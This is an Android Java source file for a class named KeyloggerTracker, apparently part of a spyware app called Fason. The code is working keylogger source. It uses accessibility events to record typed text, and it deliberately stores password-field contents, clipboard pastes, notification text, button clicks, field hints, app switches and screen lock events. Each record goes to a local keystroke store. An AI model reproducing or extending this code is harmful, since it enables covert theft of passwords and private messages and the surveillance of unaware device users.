package com.fason.app.engine.keylogger;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.content.pm.ResolveInfo;
import android.os.Build;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;

import com.fason.app.FasonApp;
import com.fason.app.core.utils.Threads;

import java.util.Collections;
import java.util.HashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.TimeUnit;

public final class KeyloggerTracker {
    private static final String TAG = "KeyloggerTracker";

    private static final long DEDUP_MS = 2000;
    private static final long SCREEN_DEDUP_MS = 3000;
    private static final long CLIPBOARD_CHECK_MS = 5000;
    private static final long CLIPBOARD_SET_WINDOW_MS = 5000;
    private static final int MAX_TEXT = 500;
    private static final int MAX_PASSWORD = 500;
    private static final int MAX_NOTIF = 300;
    private static final int MAX_PASTE = 200;
    private static final int MAX_CLICK = 100;
    private static final int MAX_HINT = 100;

    private final KeystrokeStore store;
    private final ClipboardManager clipboardMgr;
    private final ExecutorService storeExec = Threads.singleDaemon("keystore");
    private final Map<String, Boolean> systemPkgCache = new ConcurrentHashMap<>();
    private final Map<String, String> appNameCache = new ConcurrentHashMap<>();

    private volatile String currentPackage = "";
    private volatile String lastCapturedText = "";
    private volatile long lastCaptureTime = 0;
    private volatile String lastHint = "";
    private volatile long lastClipboardSetTime = 0;
    private volatile String cachedClipboardText = "";
    private volatile long lastClipboardCheck = 0;
    private volatile String lastScreenEventType = "";
    private volatile long lastScreenEventTime = 0;
    private volatile Set<String> imePackages;

    public KeyloggerTracker(@NonNull Context ctx, @NonNull KeystrokeStore store) {
        this.clipboardMgr =
                (ClipboardManager)
                        ctx.getApplicationContext().getSystemService(Context.CLIPBOARD_SERVICE);
        this.store = store;
    }

    public void handleEvent(@Nullable AccessibilityEvent event) {
        if (event == null) return;
        int type = event.getEventType();
        try {
            switch (type) {
                case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED:
                    handleWindowStateChange(event);
                    break;
                case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED:
                    captureText(event);
                    break;
                case AccessibilityEvent.TYPE_VIEW_FOCUSED:
                    handleFocusEvent(event);
                    break;
                case AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED:
                    captureNotification(event);
                    break;
                case AccessibilityEvent.TYPE_VIEW_CLICKED:
                    captureClick(event);
                    break;
            }
        } catch (Exception e) {
            Log.w(TAG, "event handle failed", e);
        }
    }

    public void onScreenStateChanged(boolean screenOn, boolean locked) {
        long now = System.currentTimeMillis();
        String eventType;
        String message;
        if (!screenOn) {
            eventType = "screen_off";
            message = "Screen turned off";
        } else if (locked) {
            eventType = "screen_lock";
            message = "Screen locked (PIN/pattern required)";
        } else {
            eventType = "screen_unlock";
            message = "Screen unlocked";
        }
        if (eventType.equals(lastScreenEventType) && now - lastScreenEventTime < SCREEN_DEDUP_MS) {
            return;
        }
        lastScreenEventType = eventType;
        lastScreenEventTime = now;
        insert(
                currentPackage != null ? currentPackage : "system",
                message,
                false,
                eventType,
                0,
                null,
                now);
    }

    private void handleWindowStateChange(@NonNull AccessibilityEvent event) {
        try {
            CharSequence pkgSeq = event.getPackageName();
            if (pkgSeq == null) return;
            String pkg = pkgSeq.toString();
            if (pkg.isEmpty() || isSystemOrImePackage(pkg)) return;
            if (pkg.equals(currentPackage)) return;
            if (isTransientWindow(event)) return;
            String oldPackage = currentPackage;
            currentPackage = pkg;
            if (!oldPackage.isEmpty() && !isSystemOrImePackage(oldPackage)) {
                String msg = "Switched from " + getAppName(oldPackage) + " to " + getAppName(pkg);
                insert("system", msg, false, "app_switch", 0, null, System.currentTimeMillis());
                lastCapturedText = "";
            }
        } catch (Exception ignored) {
        }
    }

    private void handleFocusEvent(@NonNull AccessibilityEvent event) {
        AccessibilityNodeInfo source = null;
        try {
            source = event.getSource();
            if (source == null) return;
            boolean isEditable = false;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                isEditable = source.isEditable();
            }
            if (!isEditable && !source.isPassword()) return;
            int inputType = safeInputType(source);
            String viewId = safeViewId(source);
            CharSequence hint = null;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                hint = source.getHintText();
            }
            if (hint != null && hint.length() > 0) {
                String hintStr = hint.toString().trim();
                if (!hintStr.isEmpty() && !hintStr.equals(lastHint)) {
                    lastHint = hintStr;
                    insert(
                            currentPackage,
                            "[Field: " + truncate(hintStr, MAX_HINT) + "]",
                            source.isPassword(),
                            "field_focus",
                            inputType,
                            viewId,
                            System.currentTimeMillis());
                }
            }
        } catch (Exception ignored) {
        } finally {
            try {
                if (source != null) source.recycle();
            } catch (Exception ignored) {
            }
        }
    }

    private void captureText(@NonNull AccessibilityEvent event) {
        try {
            updatePackageFromEvent(event);
            List<CharSequence> textList = event.getText();
            if (textList == null || textList.isEmpty()) return;
            String fullText = joinTexts(textList).trim();
            if (fullText.isEmpty()) return;
            boolean isPassword = event.isPassword();
            int inputType = 0;
            String viewId = null;
            AccessibilityNodeInfo source = event.getSource();
            if (source != null) {
                try {
                    if (!isPassword) isPassword = source.isPassword();
                    inputType = safeInputType(source);
                    viewId = safeViewId(source);
                } catch (Exception ignored) {
                } finally {
                    try {
                        source.recycle();
                    } catch (Exception ignored) {
                    }
                }
            }
            long now = System.currentTimeMillis();
            int maxLen = isPassword ? MAX_PASSWORD : MAX_TEXT;

            if (isPassword) {
                if (isDuplicate(fullText, now)) return;
                insert(
                        currentPackage,
                        truncate(fullText, maxLen),
                        true,
                        "password",
                        inputType,
                        viewId,
                        now);
                lastCapturedText = fullText;
                lastCaptureTime = now;
                return;
            }
            if (isClipboardPaste(fullText)) {
                insert(
                        currentPackage,
                        "[Pasted: " + truncate(fullText, MAX_PASTE) + "]",
                        false,
                        "clipboard_paste",
                        inputType,
                        viewId,
                        now);
                lastCapturedText = fullText;
                lastCaptureTime = now;
                return;
            }
            int addedCount = event.getAddedCount();
            int fromIndex = event.getFromIndex();
            if (addedCount > 0 && fromIndex >= 0 && fromIndex + addedCount <= fullText.length()) {
                String newText = fullText.substring(fromIndex, fromIndex + addedCount).trim();
                if (!newText.isEmpty()) {
                    if (isDuplicate(newText, now)) return;
                    insert(
                            currentPackage,
                            truncate(newText, maxLen),
                            false,
                            "text",
                            inputType,
                            viewId,
                            now);
                    lastCapturedText = fullText;
                    lastCaptureTime = now;
                }
                return;
            }
            if (isDuplicate(fullText, now)) return;
            insert(
                    currentPackage,
                    truncate(fullText, maxLen),
                    false,
                    "text",
                    inputType,
                    viewId,
                    now);
            lastCapturedText = fullText;
            lastCaptureTime = now;
        } catch (Exception e) {
            Log.w(TAG, "captureText failed", e);
        }
    }

    private void captureNotification(@NonNull AccessibilityEvent event) {
        try {
            List<CharSequence> textList = event.getText();
            if (textList == null || textList.isEmpty()) return;
            String text = joinTexts(textList).trim();
            if (text.isEmpty()) return;
            CharSequence pkgSeq = event.getPackageName();
            String pkg = pkgSeq != null ? pkgSeq.toString() : "unknown";
            if (isSystemOrImePackage(pkg)) return;
            insert(
                    pkg,
                    "[Notif: " + truncate(text, MAX_NOTIF) + "]",
                    false,
                    "notification",
                    0,
                    null,
                    System.currentTimeMillis());
        } catch (Exception ignored) {
        }
    }

    private void captureClick(@NonNull AccessibilityEvent event) {
        AccessibilityNodeInfo source = null;
        try {
            source = event.getSource();
            if (source == null) return;
            String label = getNodeLabel(source);
            int inputType = safeInputType(source);
            String viewId = safeViewId(source);
            try {
                source.recycle();
            } catch (Exception ignored) {
            }
            source = null;
            if (label == null || label.isEmpty()) return;
            if (label.length() == 1 && label.charAt(0) >= '0' && label.charAt(0) <= '9') return;
            insert(
                    currentPackage,
                    "[Click: " + truncate(label, MAX_CLICK) + "]",
                    false,
                    "click",
                    inputType,
                    viewId,
                    System.currentTimeMillis());
        } catch (Exception ignored) {
            try {
                if (source != null) source.recycle();
            } catch (Exception ignored2) {
            }
        }
    }

    private void updatePackageFromEvent(@NonNull AccessibilityEvent event) {
        CharSequence pkg = event.getPackageName();
        if (pkg != null) {
            String pkgStr = pkg.toString();
            if (!pkgStr.isEmpty() && !pkgStr.equals(currentPackage)) {
                currentPackage = pkgStr;
            }
        }
    }

    private boolean isSystemOrImePackage(@Nullable String pkg) {
        if (pkg == null || pkg.isEmpty()) return true;
        if ("com.android.systemui".equals(pkg)) return true;
        if ("android".equals(pkg)) return true;
        Boolean cached = systemPkgCache.get(pkg);
        if (cached != null) return cached;
        boolean result = computeIsSystemOrIme(pkg);
        systemPkgCache.put(pkg, result);
        return result;
    }

    private boolean computeIsSystemOrIme(@NonNull String pkg) {
        try {
            Context ctx = FasonApp.getContext();
            PackageManager pm = ctx.getPackageManager();

            Set<String> imes = imePackages;
            if (imes == null) {
                Set<String> found = new HashSet<>();
                try {
                    List<ResolveInfo> imeServices =
                            pm.queryIntentServices(new Intent("android.view.InputMethod"), 0);
                    if (imeServices != null) {
                        for (ResolveInfo ri : imeServices) {
                            if (ri != null && ri.serviceInfo != null) {
                                found.add(ri.serviceInfo.packageName);
                            }
                        }
                    }
                } catch (Exception ignored) {
                }
                imes = Collections.unmodifiableSet(found);
                imePackages = imes;
            }
            if (imes.contains(pkg)) return true;

            ApplicationInfo info = pm.getApplicationInfo(pkg, 0);
            boolean isSystem = (info.flags & ApplicationInfo.FLAG_SYSTEM) != 0;
            boolean isUpdatedSystem = (info.flags & ApplicationInfo.FLAG_UPDATED_SYSTEM_APP) != 0;
            return isSystem || isUpdatedSystem;
        } catch (Exception e) {
            return false;
        }
    }

    private boolean isTransientWindow(@NonNull AccessibilityEvent event) {
        AccessibilityNodeInfo source = null;
        try {
            source = event.getSource();
            if (source == null) return false;
            if (!source.isVisibleToUser()) return true;
            if (source.getChildCount() == 0 && !source.isClickable()) return true;
            return false;
        } catch (Exception ignored) {
            return false;
        } finally {
            try {
                if (source != null) source.recycle();
            } catch (Exception ignored) {
            }
        }
    }

    @Nullable
    private String getNodeLabel(@Nullable AccessibilityNodeInfo node) {
        if (node == null) return null;
        CharSequence text = node.getText();
        if (text != null && text.length() > 0) return text.toString().trim();
        CharSequence desc = node.getContentDescription();
        if (desc != null && desc.length() > 0) return desc.toString().trim();
        return null;
    }

    @NonNull
    private String joinTexts(@Nullable List<CharSequence> textList) {
        if (textList == null || textList.isEmpty()) return "";
        StringBuilder sb = new StringBuilder();
        for (CharSequence cs : textList) {
            if (cs != null) sb.append(cs);
        }
        return sb.toString();
    }

    private boolean isDuplicate(@NonNull String text, long now) {
        return text.equals(lastCapturedText) && (now - lastCaptureTime) < DEDUP_MS;
    }

    private boolean isClipboardPaste(@Nullable String text) {
        if (text == null || text.length() < 4) return false;
        long now = System.currentTimeMillis();
        if (now - lastClipboardCheck > CLIPBOARD_CHECK_MS) {
            updateClipboardSnapshot();
            lastClipboardCheck = now;
        }
        if (now - lastClipboardSetTime > CLIPBOARD_SET_WINDOW_MS) return false;
        String clipText = cachedClipboardText;
        if (clipText == null || clipText.isEmpty()) return false;
        return text.contains(clipText.trim());
    }

    private void updateClipboardSnapshot() {
        try {
            if (clipboardMgr == null || !clipboardMgr.hasPrimaryClip()) {
                cachedClipboardText = "";
                return;
            }
            ClipData clip = clipboardMgr.getPrimaryClip();
            if (clip == null || clip.getItemCount() == 0) {
                cachedClipboardText = "";
                return;
            }
            Context ctx = FasonApp.getContext();
            CharSequence clipText = clip.getItemAt(0).coerceToText(ctx);
            String text = clipText != null ? clipText.toString().trim() : "";
            if (!text.equals(cachedClipboardText)) {
                lastClipboardSetTime = System.currentTimeMillis();
            }
            cachedClipboardText = text;
        } catch (Exception ignored) {
            cachedClipboardText = "";
        }
    }

    @NonNull
    private String getAppName(@Nullable String pkg) {
        if (pkg == null || pkg.isEmpty()) return "unknown";
        String cached = appNameCache.get(pkg);
        if (cached != null) return cached;
        String name = pkg;
        try {
            Context ctx = FasonApp.getContext();
            PackageManager pm = ctx.getPackageManager();
            ApplicationInfo info = pm.getApplicationInfo(pkg, 0);
            CharSequence label = pm.getApplicationLabel(info);
            if (label != null) name = label.toString();
        } catch (Exception e) {
            name = pkg;
        }
        appNameCache.put(pkg, name);
        return name;
    }

    @NonNull
    private static String truncate(@Nullable String s, int max) {
        if (s == null) return "";
        if (s.length() <= max) return s;
        return s.substring(0, max) + "...";
    }

    private void insert(
            @NonNull String pkg,
            @NonNull String text,
            boolean isPassword,
            @NonNull String eventType,
            int inputType,
            @Nullable String viewId,
            long timestamp) {
        storeExec.execute(
                () -> {
                    try {
                        store.insert(
                                pkg, text, isPassword, eventType, inputType, viewId, timestamp);
                    } catch (Exception e) {
                        Log.w(TAG, "store.insert failed", e);
                    }
                });
    }

    public void shutdown() {
        storeExec.shutdown();
        try {
            if (!storeExec.awaitTermination(500, TimeUnit.MILLISECONDS)) {
                storeExec.shutdownNow();
            }
        } catch (InterruptedException e) {
            storeExec.shutdownNow();
            Thread.currentThread().interrupt();
        }
    }

    private static int safeInputType(@Nullable AccessibilityNodeInfo source) {
        if (source == null) return 0;
        try {
            return source.getInputType();
        } catch (Exception ignored) {
            return 0;
        }
    }

    private static String safeViewId(@Nullable AccessibilityNodeInfo source) {
        if (source == null) return null;
        try {
            return source.getViewIdResourceName();
        } catch (Exception ignored) {
            return null;
        }
    }
}
